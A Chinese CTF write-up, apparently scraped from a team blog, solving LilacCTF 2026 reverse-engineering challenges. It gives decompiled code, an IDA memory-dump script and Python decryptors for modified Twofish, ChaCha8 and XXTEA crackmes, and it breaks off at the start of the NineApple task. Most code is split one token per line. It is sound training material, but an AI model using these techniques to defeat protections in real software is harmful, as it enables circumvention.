<!-- 来源：https://blog.xmcve.com/2026/01/27/LilacCTF-2026-Writeup/ ｜ 抓取：2026-10-12 13:11 ｜ 发布：2026-01-27 -->
# LilacCTF 2026 Writeup

> 赛事：2026LilacCTF ｜ 方向：collections ｜ 原文：https://blog.xmcve.com/2026/01/27/LilacCTF-2026-Writeup/
> 发布日期：2026-01-27 ｜ 抓取日期：2026-10-12
> 用途：本机离线查阅（`kb search --kind cnwp`）。**版权归原作者**，不外发、不再分发。

本次 LilacCTF 2026，我们XMCVE-Polaris战队排名第2。

| 排名 |

| 队伍 |

| 总分 |

| 1 |

| Project Sekai |

| 12499.84 |

| 2 |

| XMCVE-Polaris |

| 12032.17 |

| 3 |

| Arr3stY0u |

| 11525.5 |

| 4 |

| .;,;. |

| 11059.51 |

| 5 |

| SU |

| 10140.88 |

| 6 |

| W&M |

| 9885.37 |

| 7 |

| infobahn |

| 9833.46 |

| 8 |

| 天枢Dubhe |

| 7256.06 |

| 9 |

| lz雷泽 |

| 5858.78 |

| 10 |

| Spirit+ |

| 5534 |

## RE

### C++++

调试定位到核心逻辑

```cpp
__int64 
sub_7FF7357DC6C0
(
)

{

 
void
 
*
*
v0
;
 
// rcx

 __int64 result
;
 
// rax

 __int64 v2
;
 
// rsi

 __int64 v3
;
 
// rax

 __int64 v4
;
 
// rdi

 __int64 v5
;
 
// rax

 __int64 v6
;
 
// rbx

 __int64 v7
;
 
// rbp

 __int64 v8
;
 
// rax

 __int64 v9
;
 
// rax

 __int64 v10
;
 
// rax

 __int64 v11
;
 
// rax

 __int64 v12
;
 
// rax

 
sub_7FF7358A4AB0
(
&
off_7FF735A117A0
)
;

 
sub_7FF7358A4FF0
(
10
i64
)
;

 
print
(
&
off_7FF735A07600
)
;

 
print
(
&
off_7FF735A061E0
)
;

 
print
(
&
off_7FF735A07600
)
;

 
sub_7FF7358A4B30
(
&
off_7FF735A06020
)
;

 v0 
=
 
sub_7FF7358A4AF0
(
)
;

 
if
 
(
 
!
v0 
)

 v0 
=
 
&
off_7FF735A06008
;

 result 
=
 
sub_7FF7357E7650
(
v0
,
 
3
i64
)
;

 v2 
=
 result
;

 
if
 
(
 result 
&&
 
*
(
result 
+
 
8
)
 
)

 
{

 v3 
=
 
sub_7FF735763B40
(
&
unk_7FF7359A9950
,
 
16
i64
)
;

 
*
(
v3 
+
 
16
)
 
=
 xmmword_7FF735959460
;

 v4 
=
 
sub_7FF7357DC850
(
v3
,
 
65
i64
)
;

 v5 
=
 
sub_7FF735763B40
(
&
unk_7FF7359A9950
,
 
16
i64
)
;

 
*
(
v5 
+
 
16
)
 
=
 xmmword_7FF735959450
;

 v6 
=
 
sub_7FF7357DC850
(
v5
,
 
49
i64
)
;

 v7 
=
 
sub_7FF735763A20
(
&
unk_7FF735969038
)
;

 
sub_7FF7357DC490
(
v7
,
 v4
,
 v6
)
;

 v8 
=
 
sub_7FF735761A9E
(
)
;

 v9 
=
 
(
*
(
*
*
(
v8 
+
 
8
)
 
+
 
112
i64
)
)
(
*
(
v8 
+
 
8
)
,
 v2
)
;

 v10 
=
 
sub_7FF7357DC4E0
(
v7
,
 v9
)
;

 v11 
=
 
sub_7FF7357EDD10
(
v10
)
;

 v12 
=
 
sub_7FF7357E6530
(
v11
,
 
&
off_7FF735A06DE8
,
 
&
off_7FF735A06008
)
;

 
if
 
(
 
sub_7FF7357E40D0
(
v12
,
 
&
off_7FF735A07738
)
 
)

 
{

 
sub_7FF7358A4FF0
(
11
i64
)
;

 
print
(
&
off_7FF735A060E0
)
;

 
}

 
else

 
{

 
sub_7FF7358A4FF0
(
12
i64
)
;

 
print
(
&
off_7FF735A06068
)
;

 
}

 
return
 
sub_7FF7358A5060
(
)
;

 
}

 
return
 result
;

}
```

```cpp
v10 
=
 
sub_7FF7357DC4E0
(
v7
,
 v9
)
;

v11 
=
 
sub_7FF7357EDD10
(
v10
)
;

v12 
=
 
sub_7FF7357E6530
(
v11
,
 
&
off_7FF735A06DE8
,
 
&
off_7FF735A06008
)
;
```

此处代码为加密逻辑的函数，进入函数内部分析，可以确定使用的加密算法为Twofish分组算法。

进入动态调试，可得到key的具体值

```php
debug054
:
0000018386641
C68 db 
50
h 
;
 
P
 debug054
:
0000018386641
C69 db 
99
h debug054
:
0000018386641
C6A db 
9
Ah debug054
:
0000018386641
C6B db 
35
h 
;
 
5
 debug054
:
0000018386641
C6C db 
0
F7h debug054
:
0000018386641
C6D db 
7
Fh 
;
  debug054
:
0000018386641
C6E db 
0
 debug054
:
0000018386641
C6F db 
0
 debug054
:
0000018386641
C70 db 
10
h debug054
:
0000018386641
C71 db 
0
 debug054
:
0000018386641
C72 db 
0
 debug054
:
0000018386641
C73 db 
0
 debug054
:
0000018386641
C74 db 
0
 debug054
:
0000018386641
C75 db 
0
 debug054
:
0000018386641
C76 db 
0
 debug054
:
0000018386641
C77 db 
0
 debug054
:
0000018386641
C78 db 
57
h 
;
 
W
 debug054
:
0000018386641
C79 db 
4
Fh 
;
 
O
 debug054
:
0000018386641
C7A db 
4
Eh 
;
 
N
 debug054
:
0000018386641
C7B db 
44
h 
;
 
D
 debug054
:
0000018386641
C7C db 
45
h 
;
 
E
 debug054
:
0000018386641
C7D db 
52
h 
;
 
R
 debug054
:
0000018386641
C7E db 
46
h 
;
 
F
 debug054
:
0000018386641
C7F db 
55
h 
;
 
U
 debug054
:
0000018386641
C80 db 
4
Ch 
;
 
L
 debug054
:
0000018386641
C81 db 
26
h 
;
 
&
 debug054
:
0000018386641
C82 db 
26
h 
;
 
&
 debug054
:
0000018386641
C83 db 
50
h 
;
 
P
 debug054
:
0000018386641
C84 db 
45
h 
;
 
E
 debug054
:
0000018386641
C85 db 
41
h 
;
 
A
 debug054
:
0000018386641
C86 db 
43
h 
;
 
C
 debug054
:
0000018386641
C87 db 
45
h 
;
 
E
```

使用脚本从内存dump出算法使用的表

```cpp
#
include
 
<idc.idc>

static
 
dump_mem_to_file
(
addr
,
 size
,
 out_path
)

{

 
auto
 f
,
 i
,
 b
;

 f 
=
 
fopen
(
out_path
,
 
"wb"
)
;

 
if
 
(
 f 
==
 
0
 
)

 
{

 
msg
(
"[!] Failed to open output file: %s\n"
,
 out_path
)
;

 
return
 
0
;

 
}

 
for
 
(
 i 
=
 
0
;
 i 
<
 size
;
 i 
=
 i 
+
 
1
 
)

 
{

 b 
=
 
Byte
(
addr 
+
 i
)
;

 
fputc
(
b
,
 f
)
;

 
}

 
fclose
(
f
)
;

 
msg
(
"[+] Dumped %d bytes from %a to %s\n"
,
 size
,
 addr
,
 out_path
)
;

 
return
 
1
;

}

static
 
main
(
)

{

 
auto
 v30_base
,
 v31_base
;

 v30_base 
=
 
GetRegValue
(
"R12"
)
;

 v31_base 
=
 
GetRegValue
(
"RAX"
)
;

 
msg
(
"[*] R12(v30_base)=%a RAX(v31_base)=%a\n"
,
 v30_base
,
 v31_base
)
;

 
if
 
(
 v30_base 
==
 
0
 
||
 v31_base 
==
 
0
 
)

 
{

 
msg
(
"[!] Failed to read registers (or not in debugger stop). Use manual-address script.\n"
)
;

 
return
;

 
}

 
dump_mem_to_file
(
v30_base 
+
 
0x20
,
 
0x1000
,
 
"C:\\temp\\v30_mds.bin"
)
;

 
dump_mem_to_file
(
v31_base 
+
 
0x20
,
 
0x200
,
 
"C:\\temp\\v31_q.bin"
)
;

 
msg
(
"[+] Done.\n"
)
;

}
```

在if判断中找到用于比对的密文

```cpp
if
 
(
 
sub_7FF7357E40D0
(
v12
,
 
&
off_7FF735A07738
)
 
)

{

 
sub_7FF7358A4FF0
(
11
i64
)
;

 
print
(
&
off_7FF735A060E0
)
;

}
```

写脚本得flag

```python
import
 struct

from
 pathlib 
import
 Path

# ====== load dumped tables ======

Q 
=
 Path
(
"v31_q.bin"
)
.
read_bytes
(
)

SBOX 
=
 
list
(
Q
[
:
256
]
)

INV_SBOX 
=
 
list
(
Q
[
256
:
]
)

M 
=
 Path
(
"v30_mds.bin"
)
.
read_bytes
(
)

mds 
=
 
list
(
struct
.
unpack
(
"<1024I"
,
 M
)
)

MDS 
=
 
[
mds
[
i
*
256
:
(
i
+
1
)
*
256
]
 
for
 i 
in
 
range
(
4
)
]

def
 
rol32
(
x
,
 r
)
:

 r 
&
=
 
31

 x 
&
=
 
0xFFFFFFFF

 
return
 
(
(
x 
<<
 r
)
 
&
 
0xFFFFFFFF
)
 
|
 
(
x 
>>
 
(
32
 
-
 r
)
 
if
 r 
else
 
0
)

def
 
ror32
(
x
,
 r
)
:

 r 
&
=
 
31

 x 
&
=
 
0xFFFFFFFF

 
return
 
(
x 
>>
 r
)
 
|
 
(
(
x 
<<
 
(
32
 
-
 r
)
)
 
&
 
0xFFFFFFFF
 
if
 r 
else
 
0
)

# ====== sub_7FF7357DCB60 (RS-like) ======

def
 
rs_encode
(
even_word
,
 odd_word
)
:

 
# matches DCB60: first processes a3 (odd), then a2 (even)

 res 
=
 
0

 
for
 i 
in
 
range
(
2
)
:

 v5 
=
 odd_word 
if
 i 
==
 
0
 
else
 even_word
 res 
^
=
 v5 
&
 
0xFFFFFFFF

 
for
 _ 
in
 
range
(
4
)
:

 b3 
=
 
(
res 
>>
 
24
)
 
&
 
0xFF

 v7 
=
 
29
 
if
 
(
res 
&
 
0x80000000
)
 
else
 
0

 v8 
=
 
0x8E
 
if
 
(
res 
&
 
0x01000000
)
 
else
 
0
 
# -114 as unsigned

 t0 
=
 
(
v7 
^
 
(
(
2
*
b3
)
 
&
 
0xFF
)
 
^
 v8 
^
 
(
(
b3 
>>
 
1
)
 
&
 
0x7F
)
 
^
 
(
res 
&
 
0xFF
)
)
 
&
 
0xFF

 t1 
=
 
(
(
(
res 
>>
 
8
)
 
&
 
0xFF
)
 
^
 v7 
^
 
(
(
2
*
b3
)
 
&
 
0xFF
)
)
 
&
 
0xFF

 t2 
=
 
(
v7 
^
 
(
(
2
*
b3
)
 
&
 
0xFF
)
 
^
 v8 
^
 
(
(
b3 
>>
 
1
)
 
&
 
0x7F
)
 
^
 
(
(
res 
>>
 
16
)
 
&
 
0xFF
)
)
 
&
 
0xFF

 res 
=
 t0 
|
 
(
t1 
<<
 
8
)
 
|
 
(
t2 
<<
 
16
)
 
|
 
(
b3 
<<
 
24
)

 
return
 res 
&
 
0xFFFFFFFF

# ====== sub_7FF7357DCC20 (simplified for keylen=16 / len=2 path) ======

def
 
g_func
(
ctx_s
,
 x
,
 L_words
=
None
)
:

 
"""
 ctx_s: [S0,S1] stored at a1[0],a1[1] in your analysis
 L_words: when not None, used as a3 words (key schedule path)
 """

 b0 
=
 x 
&
 
0xFF

 b1 
=
 
(
x 
>>
 
8
)
 
&
 
0xFF

 b2 
=
 
(
x 
>>
 
16
)
 
&
 
0xFF

 b3 
=
 
(
x 
>>
 
24
)
 
&
 
0xFF

 
if
 L_words 
is
 
None
:

 w0
,
 w1 
=
 ctx_s
[
0
]
,
 ctx_s
[
1
]

 
else
:

 w0
,
 w1 
=
 L_words
[
0
]
,
 L_words
[
1
]

 
# byte0 chain

 a 
=
 SBOX
[
b0
]

 b 
=
 INV_SBOX
[
(
a 
^
 
(
w1 
&
 
0xFF
)
)
 
&
 
0xFF
]

 t 
=
 MDS
[
0
]
[
(
(
w0 
&
 
0xFF
)
 
^
 b
)
 
&
 
0xFF
]

 
# byte1 chain

 a 
=
 INV_SBOX
[
b1
]

 b 
=
 INV_SBOX
[
(
a 
^
 
(
(
w1 
>>
 
8
)
 
&
 
0xFF
)
)
 
&
 
0xFF
]

 t 
^
=
 MDS
[
1
]
[
(
(
(
w0 
>>
 
8
)
 
&
 
0xFF
)
 
^
 b
)
 
&
 
0xFF
]

 
# byte2 chain

 a 
=
 SBOX
[
b2
]

 b 
=
 SBOX
[
(
a 
^
 
(
(
w1 
>>
 
16
)
 
&
 
0xFF
)
)
 
&
 
0xFF
]

 t 
^
=
 MDS
[
2
]
[
(
(
(
w0 
>>
 
16
)
 
&
 
0xFF
)
 
^
 b
)
 
&
 
0xFF
]

 
# byte3 chain

 a 
=
 INV_SBOX
[
b3
]

 b 
=
 SBOX
[
(
a 
^
 
(
(
w1 
>>
 
24
)
 
&
 
0xFF
)
)
 
&
 
0xFF
]

 t 
^
=
 MDS
[
3
]
[
(
(
(
w0 
>>
 
24
)
 
&
 
0xFF
)
 
^
 b
)
 
&
 
0xFF
]

 
return
 t 
&
 
0xFFFFFFFF

# ====== sub_7FF7357DC890 (key schedule) ======

KS0 
=
 
0x0A0A0A0A

KS1 
=
 
0x0D0D0D0D

KS2 
=
 
0x0000000D

def
 
make_ctx_and_subkeys
(
key16
:
 
bytes
)
:

 w 
=
 
list
(
struct
.
unpack
(
"<4I"
,
 key16
)
)

 even 
=
 
[
w
[
0
]
,
 w
[
2
]
]

 odd 
=
 
[
w
[
1
]
,
 w
[
3
]
]

 
# a1[v6-1-i] = RS(even[i], odd[i]) (v6=2)

 S0 
=
 rs_encode
(
even
[
0
]
,
 odd
[
0
]
)

 S1 
=
 rs_encode
(
even
[
1
]
,
 odd
[
1
]
)

 ctx_s 
=
 
[
S1
,
 S0
]
 
# reversed storage

 K 
=
 
[
]

 
for
 i 
in
 
range
(
20
)
:

 A 
=
 g_func
(
ctx_s
,
 
(
i 
*
 KS0
)
 
&
 
0xFFFFFFFF
,
 even
)

 B 
=
 rol32
(
g_func
(
ctx_s
,
 
(
KS1 
+
 i 
*
 KS0
)
 
&
 
0xFFFFFFFF
,
 odd
)
,
 
8
)

 K
.
append
(
(
A 
+
 B
)
 
&
 
0xFFFFFFFF
)

 K
.
append
(
rol32
(
(
A 
+
 
2
 
*
 B
)
 
&
 
0xFFFFFFFF
,
 KS2
)
)

 
return
 ctx_s
,
 K

# ====== block decrypt (inverse of sub_7DCA40) ======

def
 
decrypt_block
(
ct16
:
 
bytes
,
 K
,
 ctx_s
)
:

 y0
,
 y1
,
 y2
,
 y3 
=
 struct
.
unpack
(
"<4I"
,
 ct16
)

 d0 
=
 y0 
^
 K
[
4
]

 d1 
=
 y1 
^
 K
[
5
]

 d2 
=
 y2 
^
 K
[
6
]

 d3 
=
 y3 
^
 K
[
7
]

 
for
 j 
in
 
range
(
15
,
 
-
1
,
 
-
1
)
:

 
if
 j 
<
 
15
:

 
# undo the swap performed in encryption for rounds 0..14

 d0
,
 d1
,
 d2
,
 d3 
=
 d2
,
 d3
,
 d0
,
 d1

 t0 
=
 g_func
(
ctx_s
,
 d0
,
 
None
)

 t1 
=
 g_func
(
ctx_s
,
 rol32
(
d1
,
 
8
)
,
 
None
)

 F0 
=
 
(
K
[
8
 
+
 
2
*
j
]
 
+
 t0 
+
 t1
)
 
&
 
0xFFFFFFFF

 F1 
=
 
(
K
[
8
 
+
 
2
*
j 
+
 
1
]
 
+
 t0 
+
 
2
*
t1
)
 
&
 
0xFFFFFFFF

 d2 
=
 ror32
(
d2
,
 
27
)
 
^
 F0
 d3 
=
 ror32
(
d3 
^
 F1
,
 
5
)

 x0 
=
 d0 
^
 K
[
0
]

 x1 
=
 d1 
^
 K
[
1
]

 x2 
=
 d2 
^
 K
[
2
]

 x3 
=
 d3 
^
 K
[
3
]

 
return
 struct
.
pack
(
"<4I"
,
 x0
,
 x1
,
 x2
,
 x3
)

def
 
main
(
)
:

 key 
=
 
b"WONDERFUL&&PEACE"

 ctx_s
,
 K 
=
 make_ctx_and_subkeys
(
key
)

 
# correct expected hex from your .data dump (len=0x40)

 exp_hex 
=
 
"A20492152735B4F6ECBAA359DB64417BDF277A73B085666034CF38E748D8FBD4"

 ct 
=
 
bytes
.
fromhex
(
exp_hex
)

 pt 
=
 
b""
.
join
(
decrypt_block
(
ct
[
i
:
i
+
16
]
,
 K
,
 ctx_s
)
 
for
 i 
in
 
range
(
0
,
 
len
(
ct
)
,
 
16
)
)

 
print
(
pt
.
rstrip
(
b"\x00"
)
.
decode
(
"utf-8"
,
 errors
=
"replace"
)
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

### JustROM

1. 架构识别

通过分析ROM的机器码特征，识别出这是 SPARC架构 ：

9D E3 BF A0 - SPARC的 save 指令（函数序言）

81 E8 00 00 - SPARC的 restore 指令（函数返回）

81 C3 E0 08 - SPARC的 retl 指令

2. 关键函数分析

IDA看不了，直接用ghidra反编译

FUN_00004060 - 循环左移函数

```c
undefined8 
FUN_00004060
(
uint param_1
,
 undefined4 param_2
)

{

 
return
 param_1 
>>
 
(
-
(
byte
)
param_2 
&
 
0x1f
)
 
|
 param_1 
<<
 
(
(
byte
)
param_2 
&
 
0x1f
)
;

}
```

这是一个 32位循环左移（ROTL） 操作，是ChaCha系列算法的核心操作。

FUN_00004238 - ChaCha核心函数

分析代码结构发现：

循环执行8次（ for (local_4 = 0; local_4 < 8; local_4 = local_4 + 2) ，实际是4次双轮）

每次执行quarter round操作

使用旋转常数： 16, 12, 8, 7

这些特征表明这是 ChaCha算法 ，但只执行了8轮而非标准的20轮。

FUN_0000409c - 状态初始化

```cpp
param_1
[
4
]
 
=
 _DAT_40010000
;
 
// key[0]

param_1
[
5
]
 
=
 _DAT_40010004
;
 
// key[1]

.
.
.

param_1
[
0xc
]
 
=
 
1
;
 
// counter = 1

param_1
[
0xd
]
 
=
 
0x41414141
;
 
// nonce[0]

param_1
[
0xe
]
 
=
 
0x42424242
;
 
// nonce[1]

param_1
[
0xf
]
 
=
 
0x43434343
;
 
// nonce[2]
```

ChaCha状态矩阵结构（4x4，共16个32位字）：

| 位置 |

| 内容 |

| 0-3 |

| 常量 “expand 32-byte k” |

| 4-11 |

| 256-bit 密钥 |

| 12 |

| 计数器 |

| 13-15 |

| Nonce |

FUN_00004ab0 - 主验证函数

```cpp
// 密文数据

local_c8
[
0x00
-
0x1f
]
 
=
 
{
0x37
,
 
0x32
,
 
0x9b
,
 
.
.
.
}
;
 
// 32字节密文

// 假flag提示

local_c8
[
0x20
-
0x3f
]
 
=
 
"There_is_nothing_you_wanna_get.."
;

// 步骤1: 密文 XOR 假flag

for
 
(
local_4 
=
 
0
;
 local_4 
<
 
0x20
;
 local_4
++
)
 
{

 local_c8
[
local_4 
+
 
0x20
]
 
=
 local_c8
[
local_4 
+
 
0x20
]
 
^
 local_c8
[
local_4
]
;

}

// 步骤2: 生成ChaCha密钥流

FUN_00004238
(
local_c8 
+
 
0x40
,
 state
)
;

// 步骤3: 用户输入 XOR 密钥流

for
 
(
local_4 
=
 
0
;
 local_4 
<
 
0x20
;
 local_4
++
)
 
{

 input
[
local_4
]
 
=
 input
[
local_4
]
 
^
 local_c8
[
local_4 
+
 
0x40
]
;

}

// 步骤4: 比较

for
 
(
local_4 
=
 
0
;
 local_4 
<
 
0x20
;
 local_4
++
)
 
{

 
if
 
(
input
[
local_4
]
 
!=
 local_c8
[
local_4 
+
 
0x20
]
)
 
goto
 fail
;

}
```

3. 数据提取

从ROM末尾（偏移0x10000）提取关键数据：

密钥（32字节，大端序） :

```none
11 22 33 44 55 66 77 88 99 AA BB CC DD EE FF 00
DE AD BE EF CA FE BA BE 0B AD F0 0D 13 37 13 37
```

Nonce :

```none
41 41 41 41 42 42 42 42 43 43 43 43
```

密文（32字节） :

```none
37 32 9b f6 36 a9 18 fc f2 e7 49 73 61 49 f8 d4
4c f2 6a c9 3c 4c 62 83 78 12 5c 05 5f 30 95 9d
```

4. 解密算法

逆向加密流程：

```none
flag = keystream XOR (ciphertext XOR fake_flag)
```

关键发现：

使用 8轮ChaCha （而非标准20轮）

密钥使用 大端序 读取

5. 解密脚本

```python
import
 struct

def
 
rotl
(
x
,
 n
)
:

 
return
 
(
(
x 
<<
 n
)
 
|
 
(
x 
>>
 
(
32
 
-
 n
)
)
)
 
&
 
0xFFFFFFFF

def
 
quarter_round
(
state
,
 a
,
 b
,
 c
,
 d
)
:

 state
[
a
]
 
=
 
(
state
[
a
]
 
+
 state
[
b
]
)
 
&
 
0xFFFFFFFF

 state
[
d
]
 
^
=
 state
[
a
]

 state
[
d
]
 
=
 rotl
(
state
[
d
]
,
 
16
)

 state
[
c
]
 
=
 
(
state
[
c
]
 
+
 state
[
d
]
)
 
&
 
0xFFFFFFFF

 state
[
b
]
 
^
=
 state
[
c
]

 state
[
b
]
 
=
 rotl
(
state
[
b
]
,
 
12
)

 state
[
a
]
 
=
 
(
state
[
a
]
 
+
 state
[
b
]
)
 
&
 
0xFFFFFFFF

 state
[
d
]
 
^
=
 state
[
a
]

 state
[
d
]
 
=
 rotl
(
state
[
d
]
,
 
8
)

 state
[
c
]
 
=
 
(
state
[
c
]
 
+
 state
[
d
]
)
 
&
 
0xFFFFFFFF

 state
[
b
]
 
^
=
 state
[
c
]

 state
[
b
]
 
=
 rotl
(
state
[
b
]
,
 
7
)

def
 
chacha_8rounds
(
state
)
:

 
"""ChaCha with 8 rounds (4 double-rounds)"""

 working 
=
 state
[
:
]

 
for
 _ 
in
 
range
(
4
)
:

 
# Column rounds

 quarter_round
(
working
,
 
0
,
 
4
,
 
8
,
 
12
)

 quarter_round
(
working
,
 
1
,
 
5
,
 
9
,
 
13
)

 quarter_round
(
working
,
 
2
,
 
6
,
 
10
,
 
14
)

 quarter_round
(
working
,
 
3
,
 
7
,
 
11
,
 
15
)

 
# Diagonal rounds

 quarter_round
(
working
,
 
0
,
 
5
,
 
10
,
 
15
)

 quarter_round
(
working
,
 
1
,
 
6
,
 
11
,
 
12
)

 quarter_round
(
working
,
 
2
,
 
7
,
 
8
,
 
13
)

 quarter_round
(
working
,
 
3
,
 
4
,
 
9
,
 
14
)

 
return
 
[
(
working
[
i
]
 
+
 state
[
i
]
)
 
&
 
0xFFFFFFFF
 
for
 i 
in
 
range
(
16
)
]

# ChaCha constants

constants 
=
 
[
0x61707865
,
 
0x3320646e
,
 
0x79622d32
,
 
0x6b206574
]

# Key (Big-Endian!)

key_bytes 
=
 
bytes
.
fromhex
(
"112233445566778899aabbccddeeff00deadbeefcafebabe0badf00d13371337"
)

key_words 
=
 
list
(
struct
.
unpack
(
'>8I'
,
 key_bytes
)
)

# Counter and Nonce

counter 
=
 
1

nonce 
=
 
[
0x41414141
,
 
0x42424242
,
 
0x43434343
]

# Build state

state 
=
 constants 
+
 key_words 
+
 
[
counter
]
 
+
 nonce

# Generate keystream (8 rounds)

keystream_words 
=
 chacha_8rounds
(
state
)

keystream 
=
 
b''
.
join
(
struct
.
pack
(
'<I'
,
 w
)
 
for
 w 
in
 keystream_words
)

# Ciphertext

ciphertext 
=
 
bytes
.
fromhex
(
"37329bf636a918fcf2e749736149f8d44cf26ac93c4c628378125c055f30959d"
)

# Fake flag hint

fake_flag 
=
 
b"There_is_nothing_you_wanna_get.."

# Decrypt: flag = keystream XOR (ciphertext XOR fake_flag)

intermediate 
=
 
bytes
(
c 
^
 f 
for
 c
,
 f 
in
 
zip
(
ciphertext
,
 fake_flag
)
)

flag 
=
 
bytes
(
i 
^
 k 
for
 i
,
 k 
in
 
zip
(
intermediate
,
 keystream
[
:
32
]
)
)

print
(
flag
.
decode
(
)
)
```

Flag

```none
LilacCTF{d0ntl@@kl1kechch4atall}
```

### ezPython

1. 解包与初步分析

使用 PyInstaller 解包工具提取出以下关键文件：

main.pyc - 主程序

myalgo.pyc - 加密算法模块

crypto.pyc - 加密工具库（包含魔改的 a85decode ）

2. 分析 main.pyc

因为打包了的文件删除了魔数的，没发反编译，所以我自己随便写个py然后把魔数偷过来

通过 pycdas.exe 反汇编 main.pyc ，提取关键信息：

```python
# 常量分析

welcome_msg 
=
 
'V2VsYzBtMyBUbyBUaGUgV29ybGQgb2YgTDFsYWMgPDM='
 
# Base64

input_msg 
=
 
':i(G#8T&KiF<F_)F`JToCggs;'
 
# ASCII85 编码

right_msg 
=
 
'UmlnaHQsIGNvbmdyYXR1bGF0aW9ucyE='
 
# Base64

wrong_msg 
=
 
'V3JvbmcgRmxhZyE='
 
# Base64

# Flag 格式

flag
.
startswith
(
'LilacCTF{'
)

flag
.
endswith
(
'}'
)

len
(
flag
)
 
==
 
26
 
# 总长度 26，中间内容 16 字节

# 目标密文

res 
=
 
(
761104570
,
 
1033127419
,
 
0xDE446C05
,
 
795718415
)

# 密钥

key 
=
 struct
.
unpack
(
'<IIII'
,
 
b'1111222233334444'
)

# 加密调用

myalgo
.
btea
(
input
,
 
4
,
 key
)
```

程序逻辑 ：

读取用户输入的 flag

验证格式： LilacCTF{...} ，总长度 26

提取中间 16 字节： flag[9:25]

使用 BTEA 算法加密

与目标密文比较

3. 分析 myalgo.pyc（原始版本）

使用 Python marshal 模块读取并反汇编：

```python
# MX 函数字节码分析

# 字节码: 7c0164013f007c0064023f0041007c0064033e007c0164043e00...

# 反汇编结果:

def
 
MX
(
y
,
 z
,
 
sum
,
 k
,
 p
,
 e
)
:

 
# (z >> 5) ^ (y >> 2) + (y << 3) ^ (z << 4) ^ (sum ^ y) + (k[(p & 3) ^ e] ^ z)

 
return
 
(
(
z 
>>
 
5
)
 
^
 
(
y 
>>
 
2
)
)
 
+
 
(
(
y 
<<
 
3
)
 
^
 
(
z 
<<
 
4
)
)
 
^
 
(
sum
 
^
 y
)
 
+
 
(
k
[
(
p 
&
 
3
)
 
^
 e
]
 
^
 z
)
```

btea 函数 ：

DELTA = 1163219540 (0x45545854)

标准 XXTEA 变种，但 MX 函数被修改

4. 关键发现：crypto.py 中的运行时字节码修补

分析 crypto.pyc 的 a85decode 函数，发现它会 在运行时修改 myalgo.MX 函数的字节码 ！

从常量列表中提取修补信息：

```python
# 修补位置和值

位置 
3
:
 
0x01
 
-
>
 
0x03
 
# LOAD_CONST 1(=5) -> LOAD_CONST 3(=3)

位置 
9
:
 
0x02
 
-
>
 
0x01
 
# LOAD_CONST 2(=2) -> LOAD_CONST 1(=5)

位置 
17
:
 
0x03
 
-
>
 
0x04
 
# LOAD_CONST 3(=3) -> LOAD_CONST 4(=4)

位置 
23
:
 
0x04
 
-
>
 
0x02
 
# LOAD_CONST 4(=4) -> LOAD_CONST 2(=2)

# 常量表: [None, 5, 2, 3, 4]
```

同时发现操作码也被修改：

```none
位置 10: 0x3f (BINARY_RSHIFT) -> 0x3e (BINARY_LSHIFT)
位置 18: 0x3e (BINARY_LSHIFT) -> 0x3f (BINARY_RSHIFT)
```

5. 还原修补后的 MX 函数

| 位置 |

| 原始 |

| 修补后 |

| 效果 |

| 移位值1 |

| 5 |

| 3 |

| z >> 5 → z << 3 |

| 移位值2 |

| 2 |

| 5 |

| y >> 2 → y >> 5 |

| 移位值3 |

| 3 |

| 4 |

| y << 3 → y << 4 |

| 移位值4 |

| 4 |

| 2 |

| z << 4 → z >> 2 |

| 操作符(位置10) |

| >> |

| << |

| y >> → y << |

| 操作符(位置18) |

| << |

| >> |

| y << → y >> |

修补后的 MX 函数 ：

```python
def
 
MX_patched
(
y
,
 z
,
 sum_val
,
 k
,
 p
,
 e
)
:

 part1 
=
 
(
z 
<<
 
3
)
 
^
 
(
y 
>>
 
5
)
 
# 原: (z >> 5) ^ (y >> 2)

 part2 
=
 
(
y 
<<
 
4
)
 
^
 
(
z 
>>
 
2
)
 
# 原: (y << 3) ^ (z << 4)

 part3 
=
 sum_val 
^
 y
 part4 
=
 k
[
(
p 
&
 
3
)
 
^
 e
]
 
^
 z
 
return
 
(
(
part1 
+
 part2
)
 
^
 
(
part3 
+
 part4
)
)
 
&
 
0xFFFFFFFF
```

6. 编写解密脚本

```python
import
 struct

def
 
u32
(
x
)
:

 
return
 x 
&
 
0xFFFFFFFF

def
 
MX_patched
(
y
,
 z
,
 sum_val
,
 k
,
 p
,
 e
)
:

 
"""修补后的 MX 函数"""

 part1 
=
 u32
(
z 
<<
 
3
)
 
^
 
(
y 
>>
 
5
)

 part2 
=
 u32
(
y 
<<
 
4
)
 
^
 
(
z 
>>
 
2
)

 part3 
=
 sum_val 
^
 y
 part4 
=
 k
[
(
p 
&
 
3
)
 
^
 e
]
 
^
 z
 
return
 u32
(
(
part1 
+
 part2
)
 
^
 
(
part3 
+
 part4
)
)

def
 
btea_decrypt
(
v
,
 n
,
 k
,
 delta
=
1163219540
)
:

 
"""BTEA 解密"""

 q 
=
 
6
 
+
 
52
 
//
 n
 total_sum 
=
 u32
(
q 
*
 delta
)

 
 
while
 total_sum 
!=
 
0
:

 e 
=
 
(
total_sum 
>>
 
2
)
 
&
 
3

 
 
# 解密 v[n-1]

 y 
=
 v
[
0
]

 z 
=
 v
[
n 
-
 
2
]

 v
[
n 
-
 
1
]
 
=
 u32
(
v
[
n 
-
 
1
]
 
-
 MX_patched
(
y
,
 z
,
 total_sum
,
 k
,
 n 
-
 
1
,
 e
)
)

 
 
# 从 n-2 到 0 解密

 
for
 p 
in
 
range
(
n 
-
 
2
,
 
-
1
,
 
-
1
)
:

 y 
=
 v
[
(
p 
+
 
1
)
 
%
 n
]

 z 
=
 v
[
p 
-
 
1
]
 
if
 p 
>
 
0
 
else
 v
[
n 
-
 
1
]

 v
[
p
]
 
=
 u32
(
v
[
p
]
 
-
 MX_patched
(
y
,
 z
,
 total_sum
,
 k
,
 p
,
 e
)
)

 
 total_sum 
=
 u32
(
total_sum 
-
 delta
)

 
 
return
 v

# 目标密文

cipher 
=
 
[
761104570
,
 
1033127419
,
 
0xDE446C05
,
 
795718415
]

# 密钥

key 
=
 
list
(
struct
.
unpack
(
'<IIII'
,
 
b'1111222233334444'
)
)

# 解密

plaintext 
=
 btea_decrypt
(
cipher
,
 
4
,
 key
)

flag_middle 
=
 struct
.
pack
(
'<IIII'
,
 
*
plaintext
)
.
decode
(
'utf-8'
)

print
(
f"Flag: LilacCTF{{
{
flag_middle
}
}}"
)
```

```none
Flag: LilacCTF{e@sy_Pyth0n_SMC!}
```

### NineApple

1. 文件识别

题目提供的文件结构：

```none
_CodeSignature/
embedded.mobileprovision
Info.plist
Nine <- 主二进制文件
PkgInfo
```

